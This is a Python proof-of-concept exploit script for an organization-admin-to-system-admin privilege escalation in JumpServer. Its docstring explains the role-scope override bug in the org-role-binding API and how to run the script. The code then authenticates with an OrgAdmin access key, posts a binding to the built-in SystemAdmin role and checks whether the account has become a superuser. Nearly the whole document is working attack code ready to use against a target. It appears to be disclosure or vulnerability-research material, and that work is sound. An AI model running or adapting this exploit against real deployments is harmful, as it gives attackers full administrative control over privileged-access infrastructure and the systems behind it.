#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
JumpServer — Organization Admin -> global System Admin privilege escalation via
role-scope override in the org-role-binding API.

CWE-269 (Improper Privilege Management) / CWE-274 (Improper Handling of Insufficient Privileges).

Dynamically verified end-to-end on official jumpserver/jms_all:v4.10.16:
  an OrgAdmin (is_superuser=False) POSTs an org-role-binding referencing the built-in
  SystemAdmin role; the stored binding's scope is overwritten to 'system' and the
  attacker becomes is_superuser=True.

ROOT CAUSE
OrgRoleBindingSerializer does not restrict the `role` field to org-scope roles.
OrgRoleBinding.save() sets scope='org', then the parent RoleBinding.save() overwrites it
with self.role.scope (apps/rbac/models/rolebinding.py). When `role` is the SystemAdmin
role, the persisted scope becomes 'system', which SystemRoleBindingManager treats as a
legitimate system-level binding -> the user is a global super-admin.

AUTH
This PoC authenticates with an AccessKey (HTTP Signature) belonging to the OrgAdmin
account, which avoids the RSA-encrypted web-login flow. A web session obtained via normal
OrgAdmin login works identically. The SystemAdmin role id is the fixed built-in value
00000000-0000-0000-0000-000000000001.

DEPENDENCY:  pip install requests drf-httpsig

USAGE:
    python3 poc_02_orgadmin_to_systemadmin.py http://<target> \
        --key <orgadmin_access_key_id> --secret <orgadmin_access_key_secret> \
        [--org <org_uuid>]
"""
import argparse
import datetime

import requests
from httpsig.requests_auth import HTTPSignatureAuth

requests.packages.urllib3.disable_warnings()

SYSTEM_ADMIN_ROLE_ID = "00000000-0000-0000-0000-000000000001"


def auth(key, secret):
    return HTTPSignatureAuth(key_id=key, secret=secret, algorithm="hmac-sha256",
                             headers=["(request-target)", "accept", "date"])


def headers(org):
    return {"Accept": "application/json", "X-JMS-ORG": org,
            "Date": datetime.datetime.utcnow().strftime("%a, %d %b %Y %H:%M:%S GMT")}


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("base_url")
    ap.add_argument("--key", required=True, help="OrgAdmin AccessKey ID")
    ap.add_argument("--secret", required=True, help="OrgAdmin AccessKey Secret")
    ap.add_argument("--org", default="00000000-0000-0000-0000-000000000002",
                    help="target org UUID (default: DEFAULT org)")
    args = ap.parse_args()
    B = args.base_url.rstrip("/")
    s = requests.Session(); s.verify = False

    prof = s.get(B + "/api/v1/users/profile/", auth=auth(args.key, args.secret),
                 headers=headers(args.org), timeout=15).json()
    print("[*] acting as %r  is_superuser=%s" % (prof.get("username"), prof.get("is_superuser")))
    if prof.get("is_superuser"):
        print("[!] already superuser — use a plain OrgAdmin account."); return
    uid = prof["id"]

    body = {"user": uid, "role": SYSTEM_ADMIN_ROLE_ID}
    r = s.post(B + "/api/v1/rbac/org-role-bindings/", json=body,
               auth=auth(args.key, args.secret), headers=headers(args.org), timeout=15)
    print("[*] POST /api/v1/rbac/org-role-bindings/ body=%s -> %s" % (body, r.status_code))
    if r.status_code not in (200, 201):
        print("[-] binding rejected: %s" % r.text[:300]); return
    print("[*] stored binding scope = %r  (expected 'system' == scope override bug)"
          % r.json().get("scope"))

    prof2 = s.get(B + "/api/v1/users/profile/", auth=auth(args.key, args.secret),
                  headers=headers(args.org), timeout=15).json()
    if prof2.get("is_superuser"):
        print("[+] ESCALATION CONFIRMED: OrgAdmin is now a global SystemAdmin "
              "(is_superuser=True).")
    else:
        print("[-] not escalated (is_superuser=%s)." % prof2.get("is_superuser"))


if __name__ == "__main__":
    main()
